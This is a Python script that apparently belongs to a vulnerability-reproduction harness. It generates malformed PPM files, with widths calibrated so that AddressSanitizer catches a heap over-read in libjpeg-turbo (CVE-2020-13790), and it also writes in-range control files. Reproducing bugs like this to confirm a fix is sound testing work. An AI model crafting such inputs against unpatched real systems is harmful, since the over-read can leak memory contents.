#!/usr/bin/env python3
"""Generate PoC-shaped (large-width) probe files for libjpeg-turbo.cve-2020-13790.

Usage: ljt13790_gen_big.py OUTDIR

These files make the rescale array land near the end of a jmemmgr pool block,
so that an out-of-range raw byte sample over-reads past the malloc block and
AddressSanitizer reports it on the base build (the small files in
ljt13790_gen_cases.py violate the same invariant but read inside the pool and
do not trip ASan).  Widths were calibrated on the base build: P6 iobuffer is
w*3 bytes, P5 iobuffer is w bytes, and the first image pool has 16000 bytes of
slop.  Writes a manifest.txt of "<name> <file>" lines.  The reproducer file
(poc) is added by the caller from /testcase/reproducer.
"""
import sys
from pathlib import Path


def write(outdir, name, magic, w, h, mv, over=255, inrange=False):
    n = w * h * (3 if magic == "P6" else 1)
    body = bytearray([mv]) * n
    if not inrange:
        body[0] = over
    data = (f"{magic}\n{w} {h}\n{mv}\n").encode() + bytes(body)
    (Path(outdir) / f"{name}.ppm").write_bytes(data)
    return f"{name} {name}.ppm"


def main():
    outdir = sys.argv[1]
    Path(outdir).mkdir(parents=True, exist_ok=True)
    lines = []
    # P6 color, get_rgb_row, width 5272 (iobuffer 15816) fills the first pool
    lines.append(write(outdir, "p6big_m1_over", "P6", 5272, 2, 1))
    lines.append(write(outdir, "p6big_m2_over", "P6", 5272, 2, 2))
    lines.append(write(outdir, "p6big_m100_over", "P6", 5272, 2, 100))
    # P5 gray, get_scaled_gray_row, width 15790 (iobuffer 15790)
    lines.append(write(outdir, "p5big_m1_over", "P5", 15790, 2, 1))
    lines.append(write(outdir, "p5big_m100_over", "P5", 15790, 2, 100))
    # in-range controls at the same large widths (no over-read)
    lines.append(write(outdir, "p6big_m100_in", "P6", 5272, 2, 100, inrange=True))
    lines.append(write(outdir, "p5big_m100_in", "P5", 15790, 2, 100, inrange=True))
    (Path(outdir) / "manifest.txt").write_text("\n".join(lines) + "\n")
    print("\n".join(lines))


if __name__ == "__main__":
    main()
